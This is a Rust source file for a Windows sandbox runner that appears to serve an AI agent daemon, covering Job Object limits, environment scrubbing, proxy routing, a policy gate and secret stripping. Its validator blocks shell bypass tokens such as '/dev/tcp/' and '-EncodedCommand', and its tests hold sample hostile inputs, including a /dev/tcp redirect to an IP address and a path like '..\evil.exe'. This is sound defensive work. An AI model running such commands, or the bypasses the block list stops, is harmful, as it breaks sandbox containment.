//! Windows native lightweight sandbox runner (no Docker, no admin required).
//! Combines ParseGap-safe direct argv execution, ConstitutionGate pre-check,
//! strict env scrub + L7 Secretless proxy routing, and a hardened Win32 Job Object
//! (KILL_ON_JOB_CLOSE, process cap, 1024 MiB RAM cap, clipboard/UI isolation).

use crate::ipc::ControlState;
use crate::secretless_proxy::DEFAULT_PROXY_LISTEN;
use ga_core::constitution::{ActionRequest, ActionVerdict, ConstitutionGate};
use ga_core::ledger::FlightRecorder;
use serde::Deserialize;
use serde_json::{json, Value};
use std::collections::BTreeMap;
use std::env;
use std::io::Read;
use std::process::{Command, Stdio};
use std::sync::atomic::Ordering;
use std::sync::Arc;
use std::time::{Duration, Instant};

const MAX_OUTPUT_BYTES: usize = 65_536;
const MAX_ACTIVE_PROCESSES: u32 = 8;
const MAX_PROCESS_MEMORY_BYTES: usize = 1024 * 1024 * 1024; // 1024 MiB

#[derive(Debug, Deserialize)]
pub struct SandboxRunRequest {
    pub program: String,
    #[serde(default)]
    pub args: Vec<String>,
    #[serde(default)]
    pub cwd: Option<String>,
    #[serde(default)]
    pub timeout_secs: Option<u64>,
    #[serde(default)]
    pub env_placeholders: BTreeMap<String, String>,
    #[serde(default)]
    pub require_low_il: bool,
    #[serde(default)]
    pub require_appcontainer: bool,
    #[serde(default)]
    pub low_il_scratch_dir: Option<String>,
}

fn read_capped<R: Read + Send + 'static>(mut reader: R) -> std::thread::JoinHandle<String> {
    std::thread::spawn(move || {
        let mut out = Vec::new();
        let mut buf = [0u8; 4096];
        while let Ok(n) = reader.read(&mut buf) {
            if n == 0 {
                break;
            }
            let remaining = MAX_OUTPUT_BYTES.saturating_sub(out.len());
            if remaining > 0 {
                out.extend_from_slice(&buf[..n.min(remaining)]);
            }
        }
        String::from_utf8_lossy(&out).to_string()
    })
}

fn build_scrubbed_env(proxy_url: &str, extras: &BTreeMap<String, String>) -> Vec<(String, String)> {
    const ALLOWED: &[&str] = &[
        "SYSTEMROOT",
        "WINDIR",
        "COMSPEC",
        "PATHEXT",
        "PATH",
        "TEMP",
        "TMP",
    ];
    let mut vars = Vec::new();
    for key in ALLOWED {
        if let Ok(val) = env::var(key) {
            vars.push(((*key).to_string(), val));
        }
    }
    vars.push(("PYTHONUTF8".into(), "1".into()));
    vars.push(("PYTHONDONTWRITEBYTECODE".into(), "1".into()));
    vars.push(("HTTP_PROXY".into(), proxy_url.into()));
    vars.push(("HTTPS_PROXY".into(), proxy_url.into()));
    vars.push(("ALL_PROXY".into(), proxy_url.into()));
    vars.push(("NO_PROXY".into(), String::new()));
    for (k, v) in extras {
        let ku = k.to_ascii_uppercase();
        if matches!(ku.as_str(), "HTTP_PROXY" | "HTTPS_PROXY" | "ALL_PROXY" | "NO_PROXY" | "PATH") {
            continue;
        }
        // Only forward opaque placeholder tokens or non-secret config values.
        vars.push((k.clone(), v.clone()));
    }
    vars
}

#[cfg(windows)]
pub(crate) mod win {
    use super::{MAX_ACTIVE_PROCESSES, MAX_PROCESS_MEMORY_BYTES};
    use windows_sys::Win32::Foundation::{CloseHandle, HANDLE};
    use windows_sys::Win32::Security::{DISABLE_MAX_PRIVILEGE, TOKEN_ASSIGN_PRIMARY, TOKEN_DUPLICATE, TOKEN_QUERY};
    use windows_sys::Win32::System::JobObjects::{
        AssignProcessToJobObject, CreateJobObjectW, JobObjectBasicUIRestrictions,
        JobObjectExtendedLimitInformation, SetInformationJobObject, TerminateJobObject,
        JOBOBJECT_BASIC_UI_RESTRICTIONS, JOBOBJECT_EXTENDED_LIMIT_INFORMATION,
        JOB_OBJECT_LIMIT_ACTIVE_PROCESS, JOB_OBJECT_LIMIT_KILL_ON_JOB_CLOSE,
        JOB_OBJECT_LIMIT_PROCESS_MEMORY, JOB_OBJECT_UILIMIT_DESKTOP,
        JOB_OBJECT_UILIMIT_EXITWINDOWS, JOB_OBJECT_UILIMIT_GLOBALATOMS,
        JOB_OBJECT_UILIMIT_READCLIPBOARD, JOB_OBJECT_UILIMIT_SYSTEMPARAMETERS,
        JOB_OBJECT_UILIMIT_WRITECLIPBOARD,
    };
    use windows_sys::Win32::System::Threading::{
        GetCurrentProcess, OpenProcess, OpenProcessToken, PROCESS_SET_QUOTA, PROCESS_TERMINATE,
    };

    pub struct HardenedJob {
        handle: HANDLE,
        pub limits_applied: bool,
        pub clipboard_ui_isolated: bool,
    }

    impl HardenedJob {
        pub fn new() -> Result<Self, String> {
            let handle = unsafe { CreateJobObjectW(std::ptr::null(), std::ptr::null()) };
            if handle.is_null() {
                return Err("CreateJobObjectW returned null".into());
            }
            let mut ext: JOBOBJECT_EXTENDED_LIMIT_INFORMATION = unsafe { std::mem::zeroed() };
            ext.BasicLimitInformation.LimitFlags = JOB_OBJECT_LIMIT_KILL_ON_JOB_CLOSE
                | JOB_OBJECT_LIMIT_ACTIVE_PROCESS
                | JOB_OBJECT_LIMIT_PROCESS_MEMORY;
            ext.BasicLimitInformation.ActiveProcessLimit = MAX_ACTIVE_PROCESSES;
            ext.ProcessMemoryLimit = MAX_PROCESS_MEMORY_BYTES;
            let ok_ext = unsafe {
                SetInformationJobObject(
                    handle,
                    JobObjectExtendedLimitInformation,
                    &ext as *const _ as *const _,
                    std::mem::size_of::<JOBOBJECT_EXTENDED_LIMIT_INFORMATION>() as u32,
                )
            };

            let mut ui: JOBOBJECT_BASIC_UI_RESTRICTIONS = unsafe { std::mem::zeroed() };
            ui.UIRestrictionsClass = JOB_OBJECT_UILIMIT_READCLIPBOARD
                | JOB_OBJECT_UILIMIT_WRITECLIPBOARD
                | JOB_OBJECT_UILIMIT_SYSTEMPARAMETERS
                | JOB_OBJECT_UILIMIT_EXITWINDOWS
                | JOB_OBJECT_UILIMIT_GLOBALATOMS
                | JOB_OBJECT_UILIMIT_DESKTOP;
            let ok_ui = unsafe {
                SetInformationJobObject(
                    handle,
                    JobObjectBasicUIRestrictions,
                    &ui as *const _ as *const _,
                    std::mem::size_of::<JOBOBJECT_BASIC_UI_RESTRICTIONS>() as u32,
                )
            };

            Ok(Self {
                handle,
                limits_applied: ok_ext != 0,
                clipboard_ui_isolated: ok_ui != 0,
            })
        }

        pub fn assign_pid(&self, pid: u32) -> Result<(), String> {
            let proc_handle = unsafe { OpenProcess(PROCESS_SET_QUOTA | PROCESS_TERMINATE, 0, pid) };
            if proc_handle.is_null() {
                return Err(format!("OpenProcess({pid}) failed"));
            }
            let ok = unsafe { AssignProcessToJobObject(self.handle, proc_handle) };
            unsafe { CloseHandle(proc_handle) };
            if ok == 0 {
                return Err(format!("AssignProcessToJobObject({pid}) failed"));
            }
            Ok(())
        }

        pub fn terminate(&self) {
            unsafe {
                let _ = TerminateJobObject(self.handle, 124);
            }
        }
    }

    impl Drop for HardenedJob {
        fn drop(&mut self) {
            if !self.handle.is_null() {
                unsafe { CloseHandle(self.handle) };
            }
        }
    }

    /// Check whether a privilege-stripped restricted token can be created on this host.
    pub fn check_restricted_token_ready() -> bool {
        unsafe {
            let mut tok: HANDLE = std::ptr::null_mut();
            let opened = OpenProcessToken(
                GetCurrentProcess(),
                TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY,
                &mut tok,
            );
            if opened == 0 || tok.is_null() {
                return false;
            }
            let mut restricted: HANDLE = std::ptr::null_mut();
            let ok = windows_sys::Win32::Security::CreateRestrictedToken(
                tok,
                DISABLE_MAX_PRIVILEGE,
                0,
                std::ptr::null(),
                0,
                std::ptr::null(),
                0,
                std::ptr::null(),
                &mut restricted,
            );
            if ok != 0 && !restricted.is_null() {
                CloseHandle(restricted);
            }
            CloseHandle(tok);
            ok != 0
        }
    }
}

#[cfg(not(windows))]
mod win {
    pub struct HardenedJob {
        pub limits_applied: bool,
        pub clipboard_ui_isolated: bool,
    }
    impl HardenedJob {
        pub fn new() -> Result<Self, String> {
            Ok(Self { limits_applied: false, clipboard_ui_isolated: false })
        }
        pub fn assign_pid(&self, _pid: u32) -> Result<(), String> { Ok(()) }
        pub fn terminate(&self) {}
    }
    pub fn check_restricted_token_ready() -> bool { false }
}

/// Reject relative path-shadowing executables and shell-wrapper obfuscation/redirection bypasses.
pub fn validate_sandbox_program(prog: &str, args: &[String]) -> Result<(), String> {
    let trimmed = prog.trim();
    if trimmed.starts_with("./") || trimmed.starts_with(".\\") || trimmed.contains("..") {
        return Err(format!("sandbox blocked path-shadowing program '{trimmed}'"));
    }
    let base = trimmed
        .rsplit(['/', '\\'])
        .next()
        .unwrap_or(trimmed)
        .to_ascii_lowercase();
    let base_no_ext = base.strip_suffix(".exe").unwrap_or(&base);
    if matches!(base_no_ext, "powershell" | "pwsh" | "cmd" | "bash" | "sh") {
        let joined = args.join(" ").to_ascii_lowercase();
        for bad in ["-encodedcommand", "-enc ", "/dev/tcp/", "/dev/udp/", "&&", "||", "&", "|", ";", ">"] {
            if joined.contains(bad) {
                return Err(format!("sandbox blocked obfuscated/chained shell wrapper arg '{bad}'"));
            }
        }
    }
    Ok(())
}

/// Run a program with direct argv (ParseGap-safe), scrubbed env, L7 proxy, and hardened Job Object.
pub fn run_sandboxed(state: &Arc<ControlState>, req: &SandboxRunRequest) -> Result<(u16, Value), String> {
    let prog = req.program.trim();
    if prog.is_empty() {
        return Err("program is required".into());
    }
    if let Err(reason) = validate_sandbox_program(prog, &req.args) {
        return Ok((403, json!({"ok": false, "error": reason})));
    }
    // Check joined argv against ConstitutionGate (fail-closed on ZeroDeletion/ZeroFinance/NoExternalSend).
    let joined_cmd = if req.args.is_empty() {
        prog.to_string()
    } else {
        format!("{prog} {}", req.args.join(" "))
    };
    let gate = ConstitutionGate;
    let action_req = ActionRequest {
        kind: "exec_shell".into(),
        target: prog.into(),
        command_line: Some(joined_cmd),
        domain: None,
        payload_bytes: None,
        tainted: false,
        approval_token: None,
        now_unix: chrono::Utc::now().timestamp(),
    };
    match gate.evaluate(&action_req, None) {
        ActionVerdict::Allow => {}
        ActionVerdict::Block(rule, reason) => {
            return Ok((
                403,
                json!({"ok": false, "error": format!("constitution blocked ({rule:?}): {reason}")}),
            ));
        }
        ActionVerdict::Quarantine { reason, .. } => {
            return Ok((403, json!({"ok": false, "error": format!("quarantined: {reason}")})));
        }
    }

    let listen = state
        .secretless_proxy
        .lock()
        .map(|p| p.listen_addr.clone())
        .unwrap_or_else(|_| DEFAULT_PROXY_LISTEN.to_string());
    let proxy_url = format!("http://{listen}");
    let mut env_vars = build_scrubbed_env(&proxy_url, &req.env_placeholders);
    let timeout = Duration::from_secs(req.timeout_secs.unwrap_or(15).clamp(1, 60));

    let use_low_il = req.require_low_il || req.low_il_scratch_dir.is_some();
    let restricted_token_checked = win::check_restricted_token_ready();
    let start = Instant::now();

        let mut token_is_appcontainer = false;
        let _ = &mut token_is_appcontainer;
        let (sandbox_tier, write_iso, read_iso, net_iso, exit_code, timed_out, assigned_ok, job_limits_applied, clipboard_ui_isolated, stdout, stderr) =
        if req.require_appcontainer {
            let cwd_ref = req.cwd.as_deref().map(str::trim).filter(|s| !s.is_empty()).map(std::path::Path::new);
            match crate::security_appcontainer_win32::spawn_appcontainer_in_hardened_job(
                prog,
                &req.args,
                cwd_ref,
                &env_vars,
                timeout,
            ) {
                Ok(out) => {
                    token_is_appcontainer = out.token_is_appcontainer;
                    (
                    "tier_2_zero_cap_appcontainer",
                    true,
                    true,
                    true,
                    out.exit_code,
                    out.timed_out,
                    out.job_assigned,
                    out.job_limits_applied,
                    out.clipboard_ui_isolated,
                    out.stdout,
                    out.stderr,
                    )
                },
                Err(e) => return Ok((403, json!({"ok": false, "error": format!("appcontainer sandbox failed closed: {e}")}))),
            }
        } else if use_low_il {
            let scratch_opt = match req.low_il_scratch_dir.as_deref().map(str::trim).filter(|s| !s.is_empty()) {
                Some(raw) => match crate::security_sandbox_win32::set_low_integrity_dir(
                    std::path::Path::new(raw),
                    Some(&state.data_dir),
                ) {
                    Ok(p) => Some(p),
                    Err(e) => return Ok((403, json!({"ok": false, "error": e}))),
                },
                None => None,
            };
            if let Some(ref sc) = scratch_opt {
                env_vars.retain(|(k, _)| !matches!(k.as_str(), "TEMP" | "TMP"));
                env_vars.push(("TEMP".into(), sc.display().to_string()));
                env_vars.push(("TMP".into(), sc.display().to_string()));
            }
            let cwd_ref = scratch_opt
                .as_deref()
                .or_else(|| req.cwd.as_deref().map(str::trim).filter(|s| !s.is_empty()).map(std::path::Path::new));
            match crate::security_sandbox_win32::spawn_low_il_in_hardened_job(
                prog,
                &req.args,
                cwd_ref,
                &env_vars,
                timeout,
            ) {
                Ok(out) => (
                    "tier_1_low_il_restricted",
                    true,
                    false,
                    false,
                    out.exit_code,
                    out.timed_out,
                    out.job_assigned,
                    out.job_limits_applied,
                    out.clipboard_ui_isolated,
                    out.stdout,
                    out.stderr,
                ),
                Err(e) => return Ok((403, json!({"ok": false, "error": format!("low-IL sandbox failed closed: {e}")}))),
            }
        } else {
            let job = win::HardenedJob::new()?;
            let mut cmd = Command::new(prog);
            cmd.args(&req.args)
                .env_clear()
                .envs(env_vars)
                .stdin(Stdio::null())
                .stdout(Stdio::piped())
                .stderr(Stdio::piped());
            if let Some(ref cwd) = req.cwd {
                if !cwd.trim().is_empty() {
                    cmd.current_dir(cwd);
                }
            }
            #[cfg(windows)]
            {
                use std::os::windows::process::CommandExt;
                const CREATE_NO_WINDOW: u32 = 0x0800_0000;
                cmd.creation_flags(CREATE_NO_WINDOW);
            }
            let mut child = cmd.spawn().map_err(|e| format!("spawn failed: {e}"))?;
            let assigned = job.assign_pid(child.id()).is_ok();
            let stdout_h = child.stdout.take().map(read_capped);
            let stderr_h = child.stderr.take().map(read_capped);
            let mut to = false;
            let ec: Option<i32>;
            loop {
                match child.try_wait() {
                    Ok(Some(status)) => { ec = status.code(); break; }
                    Ok(None) => {
                        if start.elapsed() >= timeout {
                            to = true;
                            job.terminate();
                            let _ = child.kill();
                            let _ = child.wait();
                            ec = Some(124);
                            break;
                        }
                        std::thread::sleep(Duration::from_millis(25));
                    }
                    Err(_) => { ec = None; break; }
                }
            }
            let so = stdout_h.and_then(|h| h.join().ok()).unwrap_or_default();
            let se = stderr_h.and_then(|h| h.join().ok()).unwrap_or_default();
            (
                "tier_3_job_only_trusted",
                false,
                false,
                false,
                ec,
                to,
                assigned,
                job.limits_applied,
                job.clipboard_ui_isolated,
                so,
                se,
            )
        };

    let run_id = state.sandbox_runs_count.fetch_add(1, Ordering::Relaxed) + 1;

    let result = json!({
        "ok": !timed_out && exit_code == Some(0),
        "run_id": run_id,
        "sandbox_tier": sandbox_tier,
        "write_isolation": write_iso,
        "read_isolation": read_iso,
        "kernel_network_isolation": net_iso,
        "token_is_appcontainer": token_is_appcontainer,
        "exit_code": exit_code,
        "timed_out": timed_out,
        "duration_ms": start.elapsed().as_millis() as u64,
        "env_scrubbed": true,
        "proxy_url": proxy_url,
        "job_assigned": assigned_ok,
        "job_limits_applied": job_limits_applied,
        "clipboard_ui_isolated": clipboard_ui_isolated,
        "restricted_token_checked": restricted_token_checked,
        "stdout": stdout,
        "stderr": stderr,
    });
    {
        let _lg = state.ledger_lock.lock();
        if let Ok(mut rec) = FlightRecorder::open(&state.ledger_path) {
            let _ = rec.append(
                &format!("sandbox-{run_id}"),
                "sandbox_run",
                "aegis_sandbox",
                json!({
                    "program": prog,
                    "sandbox_tier": sandbox_tier,
                    "write_isolation": write_iso,
                    "exit_code": exit_code,
                    "timed_out": timed_out,
                    "job_limits_applied": job_limits_applied,
                    "clipboard_ui_isolated": clipboard_ui_isolated,
                }),
            );
        }
    }
    Ok((200, result))
}

/// Run an internal daemon worker (curator, RSI, SupplyChainGuard) inside a hardened
/// Win32 Job Object (`KILL_ON_JOB_CLOSE`, 8-proc cap, 1024 MiB cap, clipboard UI isolation)
/// with sensitive owner/cloud secrets stripped from the child environment.
pub fn run_command_in_hardened_job(
    program: &str,
    args: &[String],
    cwd: Option<&std::path::Path>,
    timeout: Duration,
) -> Result<(Option<i32>, String, String), String> {
    run_command_in_hardened_job_with_env(program, args, cwd, &[], timeout)
}

/// Same as `run_command_in_hardened_job`, allowing non-secret extra env pairs (e.g. proxy placeholders).
pub fn run_command_in_hardened_job_with_env(
    program: &str,
    args: &[String],
    cwd: Option<&std::path::Path>,
    extra_env: &[(&str, &str)],
    timeout: Duration,
) -> Result<(Option<i32>, String, String), String> {
    const STRIPPED_SECRETS: &[&str] = &[
        "GA_TELEGRAM_BOT_TOKEN",
        "GA_TELEGRAM_OWNER_CHAT_ID",
        "OPENAI_API_KEY",
        "ANTHROPIC_API_KEY",
        "AWS_ACCESS_KEY_ID",
        "AWS_SECRET_ACCESS_KEY",
        "AWS_SESSION_TOKEN",
        "GITHUB_TOKEN",
        "GEMINI_API_KEY",
        "GOOGLE_API_KEY",
    ];
    let job = win::HardenedJob::new()?;
    let mut cmd = Command::new(program);
    cmd.args(args)
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());
    for key in STRIPPED_SECRETS {
        cmd.env_remove(key);
    }
    for (k, v) in extra_env {
        if !STRIPPED_SECRETS.iter().any(|s| s.eq_ignore_ascii_case(k)) {
            cmd.env(k, v);
        }
    }
    if let Some(dir) = cwd {
        cmd.current_dir(dir);
    }
    #[cfg(windows)]
    {
        use std::os::windows::process::CommandExt;
        const CREATE_NO_WINDOW: u32 = 0x0800_0000;
        cmd.creation_flags(CREATE_NO_WINDOW);
    }
    let mut child = cmd.spawn().map_err(|e| format!("worker spawn failed: {e}"))?;
    let _ = job.assign_pid(child.id());
    let stdout_h = child.stdout.take().map(read_capped);
    let stderr_h = child.stderr.take().map(read_capped);

    let start = Instant::now();
    let exit_code: Option<i32>;
    loop {
        match child.try_wait() {
            Ok(Some(status)) => {
                exit_code = status.code();
                break;
            }
            Ok(None) => {
                if start.elapsed() >= timeout {
                    job.terminate();
                    let _ = child.kill();
                    let _ = child.wait();
                    return Err(format!("worker timed out after {}s", timeout.as_secs()));
                }
                std::thread::sleep(Duration::from_millis(25));
            }
            Err(e) => return Err(format!("worker wait failed: {e}")),
        }
    }
    let stdout = stdout_h.and_then(|h| h.join().ok()).unwrap_or_default();
    let stderr = stderr_h.and_then(|h| h.join().ok()).unwrap_or_default();
    Ok((exit_code, stdout, stderr))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn blocks_path_shadowing_and_shell_wrapper_bypasses() {
        assert!(validate_sandbox_program("python", &["-m".into(), "pytest".into()]).is_ok());
        assert!(validate_sandbox_program("./pytest", &[]).is_err());
        assert!(validate_sandbox_program(r"..\evil.exe", &[]).is_err());
        assert!(validate_sandbox_program("powershell", &["-EncodedCommand".into(), "ZQBjAGgAbwA=".into()]).is_err());
        assert!(validate_sandbox_program("bash", &["-c".into(), "echo x > /dev/tcp/1.2.3.4/80".into()]).is_err());
    }
}
